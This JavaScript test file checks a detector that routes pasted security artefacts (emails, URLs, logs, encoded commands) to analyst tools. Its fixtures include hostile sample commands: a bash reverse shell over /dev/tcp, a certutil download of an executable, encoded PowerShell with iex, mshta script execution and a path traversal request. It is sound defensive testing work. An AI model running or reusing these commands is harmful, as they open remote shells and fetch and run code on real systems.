import assert from "node:assert/strict";
import { test } from "node:test";

import { detect } from "../assets/js/lib/detect.js";
import { TOOLS } from "../assets/js/tools.js";

const has = (slug) => TOOLS.some((t) => t.slug === slug);
const top = (text) => detect(text)[0]?.slug;
const slugs = (text) => detect(text).map((r) => r.slug);

const HEADERS = `Return-Path: <billing@invoices.example>
Received: from mail.invoices.example (mail.invoices.example [203.0.113.25])
	by mx.corp.example with ESMTPS id 4a1b2c; Mon, 21 Dec 2026 09:14:02 +0000
Authentication-Results: mx.corp.example; spf=fail smtp.mailfrom=invoices.example; dkim=none; dmarc=fail header.from=payroll.example
DKIM-Signature: v=1; a=rsa-sha256; d=invoices.example; s=sel1; h=from:to:subject; bh=abc=; b=def=
From: "Payroll Team" <payroll@payroll.example>
To: alex.doe@corp.example
Subject: Updated salary statement
Message-ID: <20261221091402.1234@invoices.example>`;

const EML = `${HEADERS}
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="==BOUNDARY=="

--==BOUNDARY==
Content-Type: text/plain; charset=utf-8

Please open the attached statement.
--==BOUNDARY==
Content-Type: application/zip; name="statement.zip"
Content-Disposition: attachment; filename="statement.zip"
Content-Transfer-Encoding: base64

UEsDBBQAAAAIAA==
--==BOUNDARY==--`;

const cases = [
  ["full .eml with attachment", EML, "phishing-triage"],
  ["raw email headers", HEADERS, "email-header-analyzer"],
  ["HTML with a form", `<!DOCTYPE html><html><body><a href="https://login.portal.example/reset">Reset</a><form action="https://collect.bad.example/p" method="post"><input name="pw"></form></body></html>`, "html-link-inspector"],
  ["Safe Links URL", "https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fpay.invoice.example%2Flogin&data=05%7C01&reserved=0", "url-unwrapper"],
  ["URL Defense URL", "https://urldefense.com/v3/__https://files.share.example/doc__;!!ABC!xyz$", "url-unwrapper"],
  ["plain URL", "https://downloads.update.example/setup.exe?id=42", "url-unwrapper"],
  ["punycode domain", "xn--pypal-4ve.example", "homoglyph-checker"],
  ["PowerShell -enc", "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", "powershell-decoder"],
  ["FromBase64String", `$s=[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('SQBFAFgA'));iex $s`, "powershell-decoder"],
  ["certutil LOLBin", "certutil.exe -urlcache -split -f http://198.51.100.7/a.txt C:\\Users\\Public\\a.exe", "lolbin-explainer"],
  ["mshta LOLBin", `mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")`, "lolbin-explainer"],
  ["JWT", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGV4QGNvcnAuZXhhbXBsZSIsImV4cCI6MTc5ODc2MTYwMH0.c2lnbmF0dXJlLWZha2U", "jwt-decoder"],
  ["PEM certificate", "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIUQ2VydGlmaWNhdGU=\n-----END CERTIFICATE-----", "certificate-decoder"],
  ["Base64 blob", "VGhpcyBpcyBhIHRlc3QgcGF5bG9hZCBmcm9tIHRoZSBsYWI=", "decoder"],
  ["AADSTS code", "AADSTS50126: Error validating credentials due to invalid username or password.", "entra-signin-errors"],
  ["Windows event XML", `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4625</EventID><Computer>WS01.corp.example</Computer></System></Event>`, "log-parser"],
  ["CEF", "CEF:0|Acme|Firewall|1.0|100|Blocked connection|5|src=192.0.2.10 dst=203.0.113.80 dpt=445", "log-parser"],
  ["bare event ID", "4625", "windows-event-lookup"],
  ["ATT&CK id", "T1059.001", "mitre-attack-lookup"],
  ["CVSS vector", "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "cvss-calculator"],
  ["SID", "S-1-5-21-1004336348-1177238915-682003330-512", "sid-lookup"],
  ["UAC value", "userAccountControl: 66048", "uac-decoder"],
  ["access mask", "Object Type: File\nAccess Mask: 0x120089", "access-mask-decoder"],
  ["user agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", "user-agent-parser"],
  ["epoch seconds", "1798761600", "timestamp-converter"],
  ["FILETIME", "134110000000000000", "timestamp-converter"],
  ["CIDR", "198.51.100.0/22", "subnet-calculator"],
  ["hex IP", "0xC0000221", "ip-obfuscation-converter"],
  ["URL with dword host", "http://3221225985/login", "ip-obfuscation-converter"],
  ["SPF record", '"v=spf1 include:_spf.mail.example ip4:192.0.2.0/24 ~all"', "spf-dmarc-checker"],
  ["DMARC record", "v=DMARC1; p=none; rua=mailto:dmarc@corp.example", "spf-dmarc-checker"],
  ["HTTP response headers", "HTTP/1.1 200 OK\nServer: nginx\nStrict-Transport-Security: max-age=31536000\nContent-Security-Policy: default-src 'self'", "security-headers"],
  ["single SHA-256", "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08", "hunt-query-generator"],
  ["single IP", "203.0.113.66", "hunt-query-generator"],
  ["alert with indicators", "Alert: host WS-114 beaconed to cdn-update.bad.example (203.0.113.66) and 198.51.100.23; dropped file hash 5d41402abc4b2a76b9719d911017c592 from hxxp://cdn-update[.]bad.example/a.bin", "ioc-extractor"],
  ["timestamped lines", "2026-12-21 09:00:01 user alex logged on\n2026-12-21 09:02:44 process started\n2026-12-21 09:05:10 file deleted\n2026-12-21 09:07:00 logoff", "timeline-builder"],
  ["JSON records", '[{"name":"a","count":1},{"name":"b","count":2}]', "json-csv-converter"],
];

for (const [name, text, slug] of cases) {
  test(`detect: ${name} → ${slug}`, () => {
    const result = detect(text);
    assert.ok(result.length, "no matches");
    assert.equal(result[0].slug, slug, JSON.stringify(result));
    assert.ok(result[0].reason.length > 5);
    assert.ok(result.length <= 5);
  });
}

test("detect: .eml lists the phishing report, then the attachment extractor and the header analyzer", () => {
  assert.deepEqual(slugs(EML).slice(0, 3), ["phishing-triage", "eml-attachment-extractor", "email-header-analyzer"]);
});

test("detect: tools that may not exist yet route only when present", () => {
  const cmd = "c^m^d /c p^o^w^e^r^s^h^e^l^l -c %COMSPEC:~-7,1%";
  if (has("cmd-deobfuscator")) assert.equal(top(cmd), "cmd-deobfuscator");
  else assert.ok(!slugs(cmd).includes("cmd-deobfuscator"));
  const sh = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1";
  if (has("linux-command-explainer")) assert.equal(top(sh), "linux-command-explainer");
  else assert.ok(!slugs(sh).includes("linux-command-explainer"));
  const log = ['192.0.2.44 - - [21/Dec/2026:09:14:02 +0000] "GET /wp-login.php HTTP/1.1" 404 512 "-" "curl/8.4.0"', '192.0.2.44 - - [21/Dec/2026:09:14:03 +0000] "GET /../../etc/passwd HTTP/1.1" 400 0 "-" "curl/8.4.0"'].join("\n");
  if (has("web-log-analyzer")) assert.equal(top(log), "web-log-analyzer");
  else assert.ok(!slugs(log).includes("web-log-analyzer"));
});

test("detect: only known slugs, sorted by score", () => {
  const known = new Set(TOOLS.map((t) => t.slug));
  for (const [, text] of cases) {
    const r = detect(text);
    for (const x of r) assert.ok(known.has(x.slug), x.slug);
    for (let i = 1; i < r.length; i++) assert.ok(r[i - 1].score >= r[i].score);
  }
});

test("detect: blank input gives nothing", () => {
  assert.deepEqual(detect(""), []);
  assert.deepEqual(detect("   \n\t "), []);
  assert.deepEqual(detect(null), []);
});

test("detect: 1 MB input finishes quickly", () => {
  const line = '192.0.2.44 - - [21/Dec/2026:09:14:02 +0000] "GET /index.php?q=aaaaaaaaaaaaaaaa HTTP/1.1" 200 512 "-" "Mozilla/5.0 (X11)"\n';
  const big = line.repeat(Math.ceil(1_048_576 / line.length));
  const nasty = "a^".repeat(300_000) + "%".repeat(200_000) + "<a ".repeat(100_000) + "S-1-5-".repeat(50_000);
  for (const text of [big, nasty, "A".repeat(1_048_576), "{".repeat(1_048_576)]) {
    const t0 = performance.now();
    detect(text);
    const ms = performance.now() - t0;
    assert.ok(ms < 1500, `took ${ms.toFixed(0)} ms`);
  }
});

test("a Sigma rule routes to the Sigma converter", () => {
  const rule = "title: Certutil download\nlogsource:\n  product: windows\n  category: process_creation\ndetection:\n  selection:\n    Image|endswith: '\\\\certutil.exe'\n    CommandLine|contains: 'urlcache'\n  condition: selection\nlevel: high\n";
  assert.equal(detect(rule)[0].slug, "sigma-converter");
});

test("detect: process creation events → process-tree, sign-in logs → signin-log-analyzer", () => {
  const sysmon = '<Event><System><EventID>1</EventID></System><EventData><Data Name="Image">C:\\Windows\\System32\\cmd.exe</Data></EventData></Event>';
  assert.equal(top(sysmon), "process-tree");
  const ssh = "Dec 20 10:00:01 web01 sshd[2211]: Failed password for invalid user admin from 203.0.113.9 port 50122 ssh2\nDec 20 10:00:03 web01 sshd[2213]: Failed password for root from 203.0.113.9 port 50124 ssh2";
  assert.equal(top(ssh), "signin-log-analyzer");
});
